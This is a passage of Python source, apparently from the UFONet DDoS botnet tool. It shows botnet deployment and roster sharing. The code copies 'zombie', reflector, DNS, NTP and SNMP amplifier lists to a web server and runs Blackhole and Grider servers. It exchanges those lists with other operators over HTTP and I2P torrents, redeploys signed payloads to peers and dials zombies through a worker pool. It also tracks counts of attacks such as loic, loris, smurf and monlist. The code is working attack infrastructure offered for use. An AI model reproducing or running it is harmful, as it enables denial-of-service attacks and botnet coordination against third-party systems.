                if not os.path.exists(np):
                    os.makedirs(np)
                    print("[AI] Created folder at: '"+self.warping_path+"'\n")
                else:
                    print("[AI] Path to folder: '"+self.warping_path+"' exists! -> [Passing!]\n")
                from pathlib import Path # import pathlib
                import shutil # import shutil
                src = 'data/'
                files=os.listdir(src)
                print("[AI] GUI [Data] has been deployed...\n")
                for fname in files:
                    shutil.copy2(os.path.join(src,fname), self.warping_path)
                    print("   - "+fname+" -> "+self.warping_path+"/"+fname)
                    os.chmod(self.warping_path+"/"+fname, self.warping_folder_permissions)
                print("")
                src2 = 'botnet/'
                files=os.listdir(src2)
                print("[AI] CORE [Botnet] has been deployed...\n")
                for fname in files:
                    shutil.copy2(os.path.join(src2,fname), self.warping_path)
                    if fname == 'zombies.txt':
                        in_file = self.warping_path+"/"+fname
                        in_data = open(in_file, "rb").read()
                        out_gz = self.warping_path+"/"+"abductions.txt.gz"
                        gzf = gzip.open(out_gz, "wb")
                        gzf.write(in_data)
                        gzf.close()
                        os.unlink(in_file)
                        print("   - "+fname+" -> "+self.warping_path+"/"+"abductions.txt.gz")
                        os.chmod(self.warping_path+"/"+"abductions.txt.gz", self.warping_folder_permissions)
                    if fname == 'aliens.txt':
                        in_file = self.warping_path+"/"+fname
                        in_data = open(in_file, "rb").read()
                        out_gz = self.warping_path+"/"+"troops.txt.gz"
                        gzf = gzip.open(out_gz, "wb")
                        gzf.write(in_data)
                        gzf.close()
                        os.unlink(in_file)
                        print("   - "+fname+" -> "+self.warping_path+"/"+"troops.txt.gz")
                        os.chmod(self.warping_path+"/"+"troops.txt.gz", self.warping_folder_permissions)
                    if fname == 'droids.txt':
                        in_file = self.warping_path+"/"+fname
                        in_data = open(in_file, "rb").read()
                        out_gz = self.warping_path+"/"+"robots.txt.gz"
                        gzf = gzip.open(out_gz, "wb")
                        gzf.write(in_data)
                        gzf.close()
                        os.unlink(in_file)
                        print("   - "+fname+" -> "+self.warping_path+"/"+"robots.txt.gz")
                        os.chmod(self.warping_path+"/"+"robots.txt.gz", self.warping_folder_permissions)
                    if fname == 'ucavs.txt':
                        in_file = self.warping_path+"/"+fname
                        in_data = open(in_file, "rb").read()
                        out_gz = self.warping_path+"/"+"drones.txt.gz"
                        gzf = gzip.open(out_gz, "wb")
                        gzf.write(in_data)
                        gzf.close()
                        os.unlink(in_file)
                        print("   - "+fname+" -> "+self.warping_path+"/"+"drones.txt.gz")
                        os.chmod(self.warping_path+"/"+"drones.txt.gz", self.warping_folder_permissions)
                    if fname == 'rpcs.txt':
                        in_file = self.warping_path+"/"+fname
                        in_data = open(in_file, "rb").read()
                        out_gz = self.warping_path+"/"+"reflectors.txt.gz"
                        gzf = gzip.open(out_gz, "wb")
                        gzf.write(in_data)
                        gzf.close()
                        os.unlink(in_file)
                        print("   - "+fname+" -> "+self.warping_path+"/"+"reflectors.txt.gz")
                        os.chmod(self.warping_path+"/"+"reflectors.txt.gz", self.warping_folder_permissions)
                    if fname == 'snmp.txt':
                        in_file = self.warping_path+"/"+fname
                        in_data = open(in_file, "rb").read()
                        out_gz = self.warping_path+"/"+"bosons.txt.gz"
                        gzf = gzip.open(out_gz, "wb")
                        gzf.write(in_data)
                        gzf.close()
                        os.unlink(in_file)
                        print("   - "+fname+" -> "+self.warping_path+"/"+"bosons.txt.gz")
                        os.chmod(self.warping_path+"/"+"bosons.txt.gz", self.warping_folder_permissions)
                    if fname == 'ntp.txt':
                        in_file = self.warping_path+"/"+fname
                        in_data = open(in_file, "rb").read()
                        out_gz = self.warping_path+"/"+"crystals.txt.gz"
                        gzf = gzip.open(out_gz, "wb")
                        gzf.write(in_data)
                        gzf.close()
                        os.unlink(in_file)
                        print("   - "+fname+" -> "+self.warping_path+"/"+"crystals.txt.gz")
                        os.chmod(self.warping_path+"/"+"crystals.txt.gz", self.warping_folder_permissions)
                    if fname == 'dns.txt':
                        in_file = self.warping_path+"/"+fname
                        in_data = open(in_file, "rb").read()
                        out_gz = self.warping_path+"/"+"warps.txt.gz"
                        gzf = gzip.open(out_gz, "wb")
                        gzf.write(in_data)
                        gzf.close()
                        os.unlink(in_file)
                        print("   - "+fname+" -> "+self.warping_path+"/"+"warps.txt.gz")
                        os.chmod(self.warping_path+"/"+"warps.txt.gz", self.warping_folder_permissions)
                    if fname == 'dorks.txt':
                        print("   - "+fname+" -> "+self.warping_path+"/"+fname)
                        os.chmod(self.warping_path+"/"+fname, self.warping_folder_permissions)
                print("")
                print("[AI] [Info] [Control] [DEPLOY] Files are ready to be shared with other 'motherships'...\n\n[AI] [Info] [DEPLOY] Other requirements:\n")
                print("   - 1) Setup web server (apache, nginx...)")
                print("   - 2) Make your web server accessible from the Internet (NAT/VPS) <-> ex: 'http(s)://<your ip>/ufonet/'")
                print("     - 3a) Start [Blackhole] with: './ufonet --blackhole' (or python3 ufonet --blackhole &)")
                print("     - 3b) Start [Grider] with: './ufonet --grider' (or python3 ufonet --grider &)")
                print("   - 4) Share your IP on the sneaknet! (ex: SHIP.RADAR) ;-)")
                print("")
            except Exception as e:
                print("[Error] "+str(e))
                print("\n[AI] Something was wrong deploying in: '/var/www/ufonet'... -> [Aborting!]\n")

        # generate [Blackhole] server to share [Zombies]
        if options.blackhole:
            self.banner()
            try:
                blackhole_lib = os.path.abspath(os.path.join('core/tools')) # add [Blackhole] lib
                sys.path.append(blackhole_lib)
                from core.tools.blackhole import BlackHole
                print("\n[AI] Initiating void generation sequence...\n")
                print('='*22 + '\n')
                app = BlackHole()
                app.start()
                while True: time.sleep(1)
            except KeyboardInterrupt:
                print("\n[AI] Terminating void generation sequence...\n")
                app.collapse()
            except Exception as e:
                print("[Error] "+str(e)) 
                print("\n[AI] Something was wrong generating [Blackhole]... -> [Aborting!]\n")

        # create [Grider] server to share [Stats/Wargames/Messages]
        if options.grider:
            self.banner()
            try:
                grider_lib = os.path.abspath(os.path.join('core/tools')) # add [Grider] lib
                sys.path.append(grider_lib)
                from core.tools.grider import Grider
                print("\n[AI] Initiating void generation sequence...\n")
                print('='*22 + '\n')
                app = Grider()
                app.start()
                while True: time.sleep(1)
            except KeyboardInterrupt:
                print("\n[AI] Terminating void generation sequence...\n")
                app.collapse()
            except Exception as e:
                print("[Error] "+str(e))
                print("\n[AI] Something was wrong generating [Grider]... -> [Aborting!]\n")

        # download list of [Zombies] from a [Blackhole] IP
        if options.dip is not None:
            options.download = True
            self.blackhole = options.dip

        # upload list of [Zombies] to a [Blackhole] IP
        if options.upip is not None:
            options.upload = True
            self.blackhole = options.upip

        # download list of [Zombies] from Community nodes (Radar) [02/02/2022 OK!]
        if options.download_nodes:
            try:
                self.banner()
                print("\n[AI] Downloading list of [Zombies] from [Radar] [Blackhole] [Nodes] ...\n")
                print('='*22 + '\n')
                download_nodes_list = self.downloading_nodes_list()
            except Exception as e:
                print ("[Error] [AI] Something wrong downloading! -> [Exiting!]\n")
                return

        # download/upload from/to a user-provided IP (kept; --up-to / --down-from)
        if getattr(options, 'download', False):
            try:
                self.banner()
                print(("\n[AI] Downloading list of [Zombies] from [Private] server: "+self.blackhole+" ...\n"))
                print('='*22 + '\n')
                download_list = self.downloading_list()
            except Exception as e:
                print("[Error] [AI] Something wrong downloading! -> [Exiting!]\n")
                return

        if getattr(options, 'upload', False):
            try:
                self.banner()
                print(("\n[AI] Uploading list of [Zombies] to [Private] server: "+self.blackhole+" ...\n"))
                print('='*22 + '\n')
                upload_list = self.uploading_list()
            except Exception as e:
                print(("[Error] [AI] Something wrong uploading! "+str(e)+" -> [Exiting!]\n"))
                if DEBUG == True:
                    traceback.print_exc()
                return
                return #sys.exit(2)

    # decentralized sharing pass: magnets -> shared_bots/ -> merged botnet lists
    def _run_p2p_pass(self, options):
        """Opt-in decentralized sharing: the successor of the old hardcoded-blackhole.

        Peers publish rosters as gzip blobs over the I2P torrent swarm and this
        node merges what it downloads; .i2p peers are dialled through the router's
        HTTP proxy. Runs after the attack flow (like the legacy --download-nodes
        did), so freshly merged rosters are used by the next run.
        """
        from .p2p import torrent as _torrent, swarm as _swarm
        from .p2p.guard import SWARM_LIMITER
        from .p2p.discovery import discover_peers, save_peers, PEERS_FILE
        from .p2p.agent import (MANIFEST_NAME, PAYLOAD_DIR, load_manifest,
                                verify_manifest, redeploy)

        if not SWARM_LIMITER.allow('p2p-pass', self.mothership_id or 'local'):
            print("[Info] [AI] [P2P] Sharing pass rate-limited (max 30/minute) -> [skipping!]\n")
            return
        _attack_follows = bool(options.target or options.mod_target or options.target_list
                               or options.search or options.dorks or options.autosearch)
        if not _attack_follows:
            self.banner()
        print("\n[AI] Decentralized sharing pass (I2P + magnet torrents)...\n")
        print('='*22 + '\n')

        shared_dir = getattr(options, 'p2p_dir', None) or _swarm.SHARED_DIR

        # -- router console client ------------------------------------------
        router = _torrent.I2PRouter(
            getattr(options, 'i2p_router', None) or _torrent.I2P_ROUTER_URL,
            http_proxy=getattr(options, 'i2p_proxy', None) or _torrent.I2P_HTTP_PROXY,
            auth=getattr(options, 'i2p_router_auth', None) or '',
        )

        # -- 1) magnets into i2psnark ----------------------------------------
        for magnet_file in (getattr(options, 'magnets', None) or []):
            if not router.reachable():
                print("[Info] [AI] [P2P] I2P router console not reachable at: '"+router.base_url+"' -> [skipping magnets!]\n")
                break
            if not router.wait_ready(5.0):
                print("[Info] [AI] [P2P] I2P router still integrating -> magnets will be added on the next pass\n")
                break
            _results = _swarm.sync_magnets(router, magnet_file)
            _added = [r for r in _results if r.ok]
            print("[Info] [AI] [P2P] Magnets from '"+str(magnet_file)+"': "+str(len(_added))+" added / "+str(len(_results))+" total\n")

        # -- 2) publish local rosters for peers ------------------------------
        if getattr(options, 'share_torrent', False):
            _published = 0
            for _category, _path in self.settings.BOTNET_FILES.items():
                _entries = _roster.read_entries(_path)
                if _swarm.publish_snapshot(shared_dir, _category, _entries):
                    _published += 1
            print("[Info] [AI] [P2P] Published "+str(_published)+" roster snapshot(s) into: '"+shared_dir+"'\n")
            print("[Info] [AI] [P2P] Seed that folder in i2psnark and share the magnet link(s) with your peers\n")

        # -- 3) merge downloaded rosters ------------------------------------
        if getattr(options, 'p2p_sync', False):
            _incoming = _swarm.scan_shared(shared_dir)
            if not _incoming:
                print("[Info] [AI] [P2P] No shared rosters found in: '"+shared_dir+"' -> [nothing to merge!]\n")
            else:
                _paths = dict(self.settings.BOTNET_FILES)
                _preview = _swarm.merge_into_army(_paths, _incoming, dry_run=True)
                _total = sum(_preview.values())
                print("[Info] [AI] [P2P] Found "+str(len(_incoming))+" shared roster(s) with "+str(_total)+" new entry(ies)\n")
                _go = _total > 0
                if _go and not self.options.forceyes:
                    try:
                        _reply = input("[AI] Merge them into the local botnet lists? (Y/n)\n")
                    except (EOFError, KeyboardInterrupt):  # closed stdin / Ctrl-C
                        print("[Info] [AI] [P2P] No answer given -> [not merging!]\n")
                        _go = False
                    else:
                        _go = not (_reply == "n" or _reply == "N")
                if _go:
                    _merged = _swarm.merge_into_army(_paths, _incoming, dry_run=False)
                    for _category, _n in _merged.items():
                        print("   - "+_category+": "+str(_n)+" new")
                    self.trans_zombies = self.trans_zombies + sum(_merged.values()) # update trans stats (p2p sharing)
                    print("")
                elif _total == 0:
                    print("[Info] [AI] [P2P] Local lists are already up to date\n")

        # -- 4) peer discovery ----------------------------------------------
        if getattr(options, 'discover_peers', False):
            _peers = discover_peers(nodes_file=self.nodes_file, globalnet_file=self.globalnet_file, key=self.crypto_key)
            _peers_file = getattr(options, 'peers_file', None) or PEERS_FILE
            save_peers(_peers_file, _peers)
            print("[Info] [AI] [P2P] Discovered "+str(len(_peers))+" peer(s) (clearnet + .i2p) -> saved to: '"+_peers_file+"'\n")

        # -- 5) signed payload auto-redeploy --------------------------------
        _agent_dir = getattr(options, 'deploy_agent', None)
        if _agent_dir:
            _manifest_file = getattr(options, 'manifest', None) or os.path.join(_agent_dir, MANIFEST_NAME)
            # F9: the default key (settings.crypto_key) is public in this repo,
            # so a manifest signed with it proves nothing. Require an explicit
            # key (flag or UFONET_MANIFEST_KEY) unless the operator opts out.
            _key = getattr(options, 'manifest_key', None) or os.environ.get('UFONET_MANIFEST_KEY') or ''
            if not _key and not getattr(options, 'force_redeploy', False):
                print("[Error] [AI] [P2P] --deploy-agent needs an explicit --manifest-key (the built-in key is public and forgeable).")
                print("[Error] [AI] [P2P] Generate one: python3 -c 'import secrets;print(secrets.token_urlsafe(32))' and share it with your peers.\n")
                return
            _key = _key or self.crypto_key
            _manifest, _signature = load_manifest(_manifest_file)
            if not _manifest:
                print("[Error] [AI] [P2P] No readable manifest at: '"+str(_manifest_file)+"' -> [Aborting agent pass!]\n")
            elif not verify_manifest(_manifest, _key, _signature):
                print("[Error] [AI] [P2P] Manifest signature check FAILED -> refusing to deploy anything\n")
            else:
                _report = redeploy(_agent_dir, _manifest, _key, signature=_signature,
                                   force=bool(getattr(options, 'force_redeploy', False)))
                if _report.get('ok'):
                    print("[Info] [AI] [P2P] Agent redeploy: "+str(_report.get('verified', 0))+" payload(s) verified and installed into: '"+_agent_dir+"'\n")
                else:
                    print("[Info] [AI] [P2P] Agent redeploy failed ("+str(_report.get('reason', 'unknown'))+")\n")

    def _ensure_dialer(self):
        """Create the attack engine's dialer for this run (once)."""
        if getattr(self, '_dialer', None) is None:
            workers = int(getattr(self.options, 'threads', 5) or 5)
            limiter = None
            rps = getattr(self.options, 'rps', None)
            if rps:
                try:
                    limiter = TokenBucket(rate=float(rps), burst=max(1.0, float(rps) / 10.0))
                except (TypeError, ValueError):
                    limiter = None
            self._dialer = ZombieDialer(workers=workers, limiter=limiter,
                                        failures=FailureTracker(threshold=3))
            self._dialer.start()
        return self._dialer

    def _dial_one(self, zombie):
        """One dialer job: dial a single zombie through the herd.

        Kept for callers that have no flags to snapshot; the queued path
        (_queue_zombie) is the one used by the pool.
        """
        from .zombie import Zombie
        return Zombie(self, zombie).connect()

    def _queue_zombie(self, zombie):
        """A1: queue one zombie on the bounded pool, snapshotting its request
        flags (head/payload/attack_mode) in THIS thread.

        A pool worker picks the job up later than the caller that queued it,
        and send_zombies()/testing() flip those flags around the submit; reading
        them at job time would dial the wrong request (or, with all three off,
        a request with no URL at all).
        """
        z = Zombie(self, zombie)
        return self._dialer.submit(zombie, lambda _name, _z=z: _z.connect(),
                                   on_skip=self._dial_skipped)

    def _dial_skipped(self, zombie):
        """A2: report a circuit-broken zombie without dialling it."""
        self.herd.new_zombie(zombie)
        self.total_zombies_failed_connection = self.total_zombies_failed_connection + 1
        if not self.options.disablepurge:
            self.discardzombies.append(zombie)
            self.num_discard_zombies = self.num_discard_zombies + 1
        self.herd.kill_zombie(zombie, [503, 0, 0], True)

    def _drain_dialer(self, timeout=None):
        """A1: wait for the queued zombies to be dialled by the bounded pool.

        The thread-per-zombie callers waited on ``herd.no_more_zombies()``
        (a ``threading.active_count()`` heuristic); a *persistent* pool keeps
        its workers alive, so that heuristic would never fire again and the
        caller would spin forever. The pool's own outstanding counter is the
        deterministic signal, still capped by the same --expire timing.
        """
        dialer = getattr(self, '_dialer', None)
        if timeout is None:
            try:
                timeout = int(self.options.expire)
            except (TypeError, ValueError):
                timeout = None
            if not timeout or timeout < 1:
                timeout = self.expire_timing
        if dialer is None:
            # no pool was started (nothing queued): fall back to the legacy
            # thread heuristic, under the same bounded wait
            deadline = time.monotonic() + timeout
            while self.herd.no_more_zombies() == False:
                if time.monotonic() >= deadline:
                    break
                time.sleep(1)
            return
        dialer.drain(timeout=timeout)

    def _retire_dialer(self):
        """A1: stop the bounded pool (purge/abandon/AI waits still count live
        threads, and pool workers would keep them elevated forever)."""
        dialer = getattr(self, '_dialer', None)
        if dialer is not None:
            dialer.stop()
            self._dialer = None

    # starting new zombie thread
    def connect_zombies(self, zombie):
        # A1: one bounded worker pool for the whole flow (was: one raw thread
        # per zombie plus a sleep-loop throttle). This is the last
        # thread-per-zombie caller: testing()'s HEAD and payload head-checks.
        self._ensure_dialer()
        try:
            self._queue_zombie(zombie)
        except Exception:
            print("[Info] [Zombies] " + zombie + " -> FAILED (cannot connect!)")
            self.total_zombies_failed_connection = self.total_zombies_failed_connection + 1 # used to manage threading pool

    # single connection handling
    def connect_zombie(self, zombie):
        z=Zombie(self,zombie)
        return z.connect()

    def extract_proxy(self, proxy):
        sep = ":"
        proxy_ip = proxy.rsplit(sep, 1)[0]
        if proxy_ip.startswith('http://'):
            proxy_ip = proxy_ip.replace('http://', '')
        elif proxy_ip.startswith('https://'):
            proxy_ip = proxy_ip.replace('https://', '')
        if proxy_ip == '127.0.0.1': # working by using 'localhost' as http proxy (privoxy, ...)
            proxy_ip = 'localhost'
        proxy_port = proxy.rsplit(sep, 1)[1]
        proxy_url = proxy_ip + ":" + proxy_port # ex: localhost:8118
        return proxy_url

    def proxy_transport(self, proxy):
        proxy_url = self.extract_proxy(proxy)
        proxy = urllib.request.ProxyHandler({'https': proxy_url})
        opener = urllib.request.build_opener(proxy)
        urllib.request.install_opener(opener)

    def check_mothership_chargo(self):
        # count + name every botnet category [I/O delegated to core.roster; was
        # 8 identical readlines() blocks -- and it crashed on a missing file]
        _sources = (
            ('zombies', 'zombies_file'), ('aliens', 'aliens_file'),
            ('droids', 'droids_file'), ('ucavs', 'ucavs_file'),
            ('rpcs', 'rpcs_file'), ('dnss', 'dnss_file'),
            ('ntps', 'ntps_file'), ('snmps', 'snmps_file'),
        )
        _total = 0
        for _name, _attr in _sources:
            try:
                _entries = _roster.read_entries(getattr(self, _attr))
            except OSError as exc:
                # "cannot read" is not "empty": report and count zero, exactly
                # like a missing file, instead of killing start_ship_engine()
                print("[Warning] Cannot read '" + str(getattr(self, _attr)) + "' (" + type(exc).__name__ + ") -> [counting 0]")
                _entries = []
            _names = []
            for _entry in _entries:
                _netloc = urlparse(_entry).netloc
                _names.append(_netloc if _netloc != "" else _entry)
            setattr(self, _name, _entries)
            setattr(self, 'list_' + _name, _names)
            # num_* counts RAW lines, as the legacy readlines() and the banner
            # counters (core.settings.count_lines) do -- one number, one meaning
            _raw = core_settings_count_lines(getattr(self, _attr))
            setattr(self, 'num_' + _name, str(_raw))
            _total += _raw
        self.total_botnet = str(_total)
        return self.total_botnet

    def _read_stats(self):
        """Mothership statistics as a dict; every known key is guaranteed.

        A missing 'core/json/' (fresh clone, or running from another cwd) and a
        truncated/foreign json both used to raise out of update_*_stats() and
        kill the run: fall back to a zeroed skeleton (written back when we can)
        instead. Values already in the file always win.
        """
        combined = dict(MOTHERSHIP_STATS)
        try:
            with open(self.mothership_stats_file, "r") as stats_json_file:
                loaded = json.load(stats_json_file)
            if isinstance(loaded, dict):
                combined.update(loaded)
                return combined
        except (OSError, ValueError, TypeError):
            pass
        directory = os.path.dirname(self.mothership_stats_file)
        try:
            if directory:
                os.makedirs(directory, exist_ok=True)
            with open(self.mothership_stats_file, "w") as stats_json_file:
                json.dump(combined, stats_json_file, indent=4)
        except OSError:
            pass
        return combined

    def _write_stats(self, data):
        """Persist the statistics dict (best effort: stats are not the attack)."""
        try:
            with open(self.mothership_stats_file, "w") as stats_json_file:
                stats_json_file.write(json.dumps(data))
        except OSError:
            pass

    def update_flying_stats(self):
        data = self._read_stats()
        aflying = data["flying"]
        aflying = str(int(aflying) + 1) # add new flying time
        data["flying"] = aflying
        self._write_stats(data)

    def update_mothership_stats(self):
        data = self._read_stats()
        acompleted = data["completed"]
        acompleted = str(int(acompleted) + 1) # add new completed attack
        data["completed"] = acompleted
        self._write_stats(data)

    def update_targets_crashed(self):
        data = self._read_stats()
        tcrashed = data["crashed"]
        tcrashed = str(int(tcrashed) + 1) # add new crashed target
        data["crashed"] = tcrashed
        self._write_stats(data)

    def update_missions_stats(self):
        data = self._read_stats()
        missions = data["missions"]
        missions = str(int(missions) + 1) # add new mission target
        data["missions"] = missions
        self._write_stats(data)

    def update_scanner_stats(self, num):
        data = self._read_stats()
        scanner = data["scanner"]
        scanner = str(int(scanner) + int(num)) # add new zombies found by dorking to mothership stats
        data["scanner"] = scanner
        self._write_stats(data)

    def update_transferred_stats(self, num):
        data = self._read_stats()
        transferred = data["transferred"]
        transferred = str(int(transferred) + int(num)) # add new zombies found by downloading via blackholes to mothership stats
        data["transferred"] = transferred
        self._write_stats(data)

    def update_max_chargo(self, chargo):
        data = self._read_stats()
        amax_chargo = data["max_chargo"]
        if int(chargo) > int(amax_chargo): # new max chargo found
            amax_chargo = chargo # add new max chargo
        else:
            amax_chargo = data["max_chargo"]
        data["max_chargo"] = amax_chargo
        self._write_stats(data)

    def update_loic_stats(self):
        data = self._read_stats()
        aloic = data["loic"]
        aloic = str(int(aloic) + 1) # add new loic attack to recorded stats
        self.total_loic = self.total_loic + 1 # add new loic attack to session stats
        data["loic"] = aloic
        self._write_stats(data)

    def update_loris_stats(self):
        data = self._read_stats()
        aloris = data["loris"]
        aloris = str(int(aloris) + 1) # add new loris attack to recorded stats
        self.total_loris = self.total_loris + 1 # add new loris attack to session stats
        data["loris"] = aloris
        self._write_stats(data)

    def update_ufosyn_stats(self):
        data = self._read_stats()
        aufosyn = data["ufosyn"]
        aufosyn = str(int(aufosyn) + 1) # add new ufosyn attack to recorded stats
        self.total_syn = self.total_syn + 1 # add new ufosyn attack to session stats
        data["ufosyn"] = aufosyn
        self._write_stats(data)

    def update_spray_stats(self):
        data = self._read_stats()
        aspray = data["spray"]
        aspray = str(int(aspray) + 1) # add new spray attack to recorded stats
        self.total_spray = self.total_spray + 1 # add new spray attack to session stats
        data["spray"] = aspray
        self._write_stats(data)

    def update_smurf_stats(self):
        data = self._read_stats()
        asmurf = data["smurf"]
        asmurf = str(int(asmurf) + 1) # add new smurf attack to recorded stats
        self.total_smurf = self.total_smurf + 1 # add new smurf attack to session stats
        data["smurf"] = asmurf
        self._write_stats(data)

    def update_fraggle_stats(self):
        data = self._read_stats()
        afraggle = data["fraggle"]
        afraggle = str(int(afraggle) + 1) # add new fraggle attack to recorded stats
        self.total_fraggle = self.total_fraggle + 1 # add new fraggle attack to session stats
        data["fraggle"] = afraggle
        self._write_stats(data)

    def update_xmas_stats(self):
        data = self._read_stats()
        axmas = data["xmas"]
        axmas = str(int(axmas) + 1) # add new xmas attack to recorded stats
        self.total_xmas = self.total_xmas + 1 # add new xmas attack to session stats
        data["xmas"] = axmas
        self._write_stats(data)

    def update_ufoack_stats(self):
        data = self._read_stats()
        aufoack = data["ufoack"]
        aufoack = str(int(aufoack) + 1) # add new ufoack attack to recorded stats
        self.total_ufoack = self.total_ufoack + 1 # add new ufoack attack to session stats
        data["ufoack"] = aufoack
        self._write_stats(data)

    def update_uforst_stats(self):
        data = self._read_stats()
        auforst = data["uforst"]
        auforst = str(int(auforst) + 1) # add new uforst attack to recorded stats
        self.total_uforst = self.total_uforst + 1 # add new uforst attack to session stats
        data["uforst"] = auforst
        self._write_stats(data)

    def update_droper_stats(self):
        data = self._read_stats()
        adroper = data["droper"]
        adroper = str(int(adroper) + 1) # add new droper attack to recorded stats
        self.total_droper = self.total_droper + 1 # add new droper attack to session stats
        data["droper"] = adroper
        self._write_stats(data)

    def update_overlap_stats(self):
        data = self._read_stats()
        aoverlap = data["overlap"]
        aoverlap = str(int(aoverlap) + 1) # add new overlap attack to recorded stats
        self.total_overlap = self.total_overlap + 1 # add new overlap attack to session stats
        data["overlap"] = aoverlap
        self._write_stats(data)

    def update_pinger_stats(self):
        data = self._read_stats()
        apinger = data["pinger"]
        apinger = str(int(apinger) + 1) # add new pinger attack to recorded stats
        self.total_pinger = self.total_pinger + 1 # add new pinger attack to session stats
        data["pinger"] = apinger
        self._write_stats(data)

    def update_ufoudp_stats(self):
        data = self._read_stats()
        aufoudp = data["ufoudp"]
        aufoudp = str(int(aufoudp) + 1) # add new ufoudp attack to recorded stats
        self.total_ufoudp = self.total_ufoudp + 1 # add new ufoudp attack to session stats
        data["ufoudp"] = aufoudp
        self._write_stats(data)

    def update_nuke_stats(self):
        data = self._read_stats()
        anuke = data["nuke"]
        anuke = str(int(anuke) + 1) # add new nuke attack to recorded stats
        self.total_nuke = self.total_nuke + 1 # add new nuke attack to session stats
        data["nuke"] = anuke
        self._write_stats(data)

    def update_tachyon_stats(self):
        data = self._read_stats()
        atachyon = data["tachyon"]
        atachyon = str(int(atachyon) + 1) # add new tachyon attack to recorded stats
        self.total_tachyon = self.total_tachyon + 1 # add new tachyon attack to session stats
        data["tachyon"] = atachyon
        self._write_stats(data)

    def update_monlist_stats(self):
        data = self._read_stats()
        amonlist = data["monlist"]
        amonlist = str(int(amonlist) + 1) # add new monlist attack to recorded stats
        self.total_monlist = self.total_monlist + 1 # add new monlist attack to session stats
        data["monlist"] = amonlist
        self._write_stats(data)

    def update_sniper_stats(self):
        data = self._read_stats()
        asniper = data["sniper"]
        asniper = str(int(asniper) + 1) # add new sniper attack to recorded stats
        self.total_sniper = self.total_sniper + 1 # add new sniper attack to session stats
        data["sniper"] = asniper
        self._write_stats(data)

    def uploading_list(self):
        from io import BytesIO
        self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
        headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
        abductions = "botnet/abductions.txt.gz"
        troops = "botnet/troops.txt.gz"
        robots = "botnet/robots.txt.gz"
        drones = "botnet/drones.txt.gz"
        reflectors = "botnet/reflectors.txt.gz"
        crystals = "botnet/crystals.txt.gz"
        warps = "botnet/warps.txt.gz"
        bosons = "botnet/bosons.txt.gz"
        if self.options.timeout: # set timeout
            try:
                timeout = int(self.options.timeout)
            except:
                timeout = 5 
        else:
            timeout = 5
        if timeout < 1:
            timeout = 5 
        try:
            print("[AI] Checking integrity of [Blackhole]: "+self.blackhole+"\n")
            if self.options.forcessl:
                if self.options.proxy: # set proxy
                    self.proxy_transport(options.proxy)
                req = urllib.request.Request('https://'+self.blackhole+'/ufonet/abductions.txt.gz', None, headers)
                abductions_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('https://'+self.blackhole+'/ufonet/troops.txt.gz', None, headers)
                troops_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('https://'+self.blackhole+'/ufonet/robots.txt.gz', None, headers)
                robots_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('https://'+self.blackhole+'/ufonet/drones.txt.gz', None, headers)
                drones_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('https://'+self.blackhole+'/ufonet/reflectors.txt.gz', None, headers)
                reflectors_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('https://'+self.blackhole+'/ufonet/crystals.txt.gz', None, headers)
                crystals_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('https://'+self.blackhole+'/ufonet/warps.txt.gz', None, headers)
                warps_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('https://'+self.blackhole+'/ufonet/bosons.txt.gz', None, headers)
                bosons_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
            else:
                if self.options.proxy: # set proxy
                    self.proxy_transport(options.proxy)
                req = urllib.request.Request('http://'+self.blackhole+'/ufonet/abductions.txt.gz', None, headers)
                abductions_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('http://'+self.blackhole+'/ufonet/troops.txt.gz', None, headers)
                troops_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('http://'+self.blackhole+'/ufonet/robots.txt.gz', None, headers)
                robots_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('http://'+self.blackhole+'/ufonet/drones.txt.gz', None, headers)
                drones_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('http://'+self.blackhole+'/ufonet/reflectors.txt.gz', None, headers)
                reflectors_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('http://'+self.blackhole+'/ufonet/crystals.txt.gz', None, headers)
                crystals_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('http://'+self.blackhole+'/ufonet/warps.txt.gz', None, headers)
                warps_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                req = urllib.request.Request('http://'+self.blackhole+'/ufonet/bosons.txt.gz', None, headers)
                bosons_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
            if abductions_reply == "" and troops_reply == "" and robots_reply == "" and drones_reply == "" and reflectors_reply == "" and crystals_reply == "" and warps_reply == "" and bosons_reply == "":
                print("[AI] [Control] [Blackhole] [Server] Reply: [VORTEX FAILED!]")
                print('-'*12 + '\n')
                print("[Error] [AI] Unable to upload list of [Zombies] to this [Blackhole] [Server] -> [Exiting!]\n")
                return
            print("[AI] [Control] [Blackhole] [Server] Reply: [VORTEX READY!] ;-)")
            f_in_abductions = gzip.open(BytesIO(abductions_reply), 'rb')
            f_out_abductions = open('botnet/abductions.txt', 'wb')
            f_out_abductions.write(f_in_abductions.read())
            f_in_abductions.close()
            f_out_abductions.close()
            num_zombies = 0
            with open('botnet/abductions.txt') as f:
                for _ in f:
                    num_zombies = num_zombies + 1
            print("\n[Info] [Blackhole] Total [Zombies]: "+ str(num_zombies))
            f_in_robots = gzip.open(BytesIO(robots_reply), 'rb')
            f_out_robots = open('botnet/robots.txt', 'wb')
            f_out_robots.write(f_in_robots.read())
            f_in_robots.close()
            f_out_robots.close()
            num_robots = 0
            with open('botnet/robots.txt') as f:
                for _ in f:
                    num_robots = num_robots + 1
            print("[Info] [Blackhole] Total [Droids] : "+ str(num_robots))
